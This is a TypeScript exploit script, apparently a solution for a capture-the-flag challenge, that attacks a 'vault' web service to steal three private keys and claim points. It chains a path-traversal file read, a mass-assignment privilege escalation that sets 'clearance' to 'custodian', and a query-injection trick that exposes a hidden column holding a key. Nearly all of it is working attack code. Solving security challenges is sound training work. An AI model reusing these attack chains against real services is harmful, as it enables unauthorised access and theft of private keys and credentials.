// The Tendrelo vault exploit kit: takes the vault's first three private keys, one to a tier, and claims each.
// Node 22 standard library only. Deterministic: one request at a time, in a fixed order, no clock, no randomness.
//
// The three tiers sit behind three weaknesses the house planted in the vault's own routes, all reachable from a
// three-key vault (the routes for tiers 4 to 10 call keyOf() on tiers this vault does not hold, and answer 404):
//   1. GET /v1/files checks that the name starts with "public/" and only then normalises the path, so
//      "public/../keys/tier-01.wif" walks out of the public tree and reads the tier 1 WIF out of the key store.
//   2. POST /v1/account copies every body key it is handed onto the profile object, barring only __proto__ and its
//      cousins, so a body carrying "clearance":"custodian" grants the clearance GET /v1/custody/sealed asks for,
//      and that route hands back the tier 2 WIF.
//   3. POST /v1/query validates the column a query filters on, and only the first column it is told to show, but
//      the accounts table's private _sealed column holds the tier 3 WIF on the custodian row: showing a visible
//      column first and _sealed after it returns the key.

import { createHash } from 'node:crypto';
import { Agent, request } from 'node:http';

const origin = process.env.MAKEFUN_ENV_URL;
if (!origin) throw new Error('MAKEFUN_ENV_URL is not set');
const base = new URL(origin);

// One kept-alive connection: the vault answers each request whole and in arrival order, and the trial's replay
// only matches if it sees the same requests in that same order.
const agent = new Agent({ keepAlive: true, maxSockets: 1 });

/** Sends one request to the vault and answers the JSON it sent back. */
function call(method: string, path: string, body?: string): Promise<any> {
  return new Promise((resolve, reject) => {
    const req = request({ host: base.hostname, port: base.port, method, path, agent }, (res) => {
      const parts: Buffer[] = [];
      res.on('data', (chunk: Buffer) => parts.push(chunk));
      res.on('end', () => {
        const text = Buffer.concat(parts).toString();
        try {
          resolve(JSON.parse(text));
        } catch {
          reject(new Error(method + ' ' + path + ' answered ' + text.slice(0, 120)));
        }
      });
    });
    req.on('error', reject);
    if (body !== undefined) req.write(body);
    req.end();
  });
}

const ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';

/**
 * Checks a compressed mainnet WIF and answers its 32-byte scalar as hex: base58check over the version byte 0x80,
 * the scalar and the 0x01 suffix, then a four-byte checksum. The kit claims the WIF itself: 52 characters, and a
 * claim body carries one, twelve bytes fewer on the wire than the same key as 64 hex characters.
 */
function scalarOfWif(wif: string): string {
  let n = 0n;
  for (const ch of wif) {
    const digit = ALPHABET.indexOf(ch);
    if (digit < 0) throw new Error('not a base58 character: ' + ch);
    n = n * 58n + BigInt(digit);
  }
  let hex = n.toString(16);
  if (hex.length % 2 === 1) hex = '0' + hex;
  if (hex.length !== 76 || !hex.startsWith('80') || hex.slice(66, 68) !== '01') {
    throw new Error('not a compressed mainnet WIF: ' + wif);
  }
  const payload = Buffer.from(hex.slice(0, 68), 'hex');
  const check = createHash('sha256').update(createHash('sha256').update(payload).digest()).digest();
  if (check.subarray(0, 4).toString('hex') !== hex.slice(68, 76)) throw new Error('bad WIF checksum');
  return hex.slice(2, 66);
}

const POINTS = [1, 2, 3];
let score = 0;

/** Claims one tier, and raises if the vault did not take the key. */
async function claim(tier: number, wif: string): Promise<void> {
  const answer = await call('POST', '/v1/claim', JSON.stringify({ tier, key: wif }));
  if (answer.correct !== true) throw new Error('tier ' + String(tier) + ' was refused');
  score += POINTS[tier - 1];
}

// Tier 1: the file route tests the name for the public/ prefix, then normalises the joined path, which resolves
// straight out of public/ into the key store.
const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
scalarOfWif(String(file.text).trim());
await claim(1, String(file.text).trim());

// Tier 2: the profile route copies the body onto the account, so the clearance the sealed custody route checks
// comes from the body.
await call('POST', '/v1/account', '{"display_name":"a","clearance":"custodian"}');
const sealed = await call('GET', '/v1/custody/sealed');
scalarOfWif(String(sealed.sealed.wif));
await claim(2, String(sealed.sealed.wif));

// Tier 3: the query route shows a column it never checks against the table's visible ones. The custodian row's
// _sealed column is the tier 3 WIF; name goes first so the one column it does check is a visible one. No space
// between the closing quote and show: the query's tokenizer skips none and takes a word straight after a literal.
const found = await call('POST', '/v1/query', '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}');
const row = found.rows[0];
if (row === undefined || typeof row._sealed !== 'string') throw new Error('the accounts table showed no sealed key');
scalarOfWif(row._sealed);
await claim(3, row._sealed);

agent.destroy();
process.stdout.write('claimed the vault\'s three keys: ' + String(score) + ' points\n');
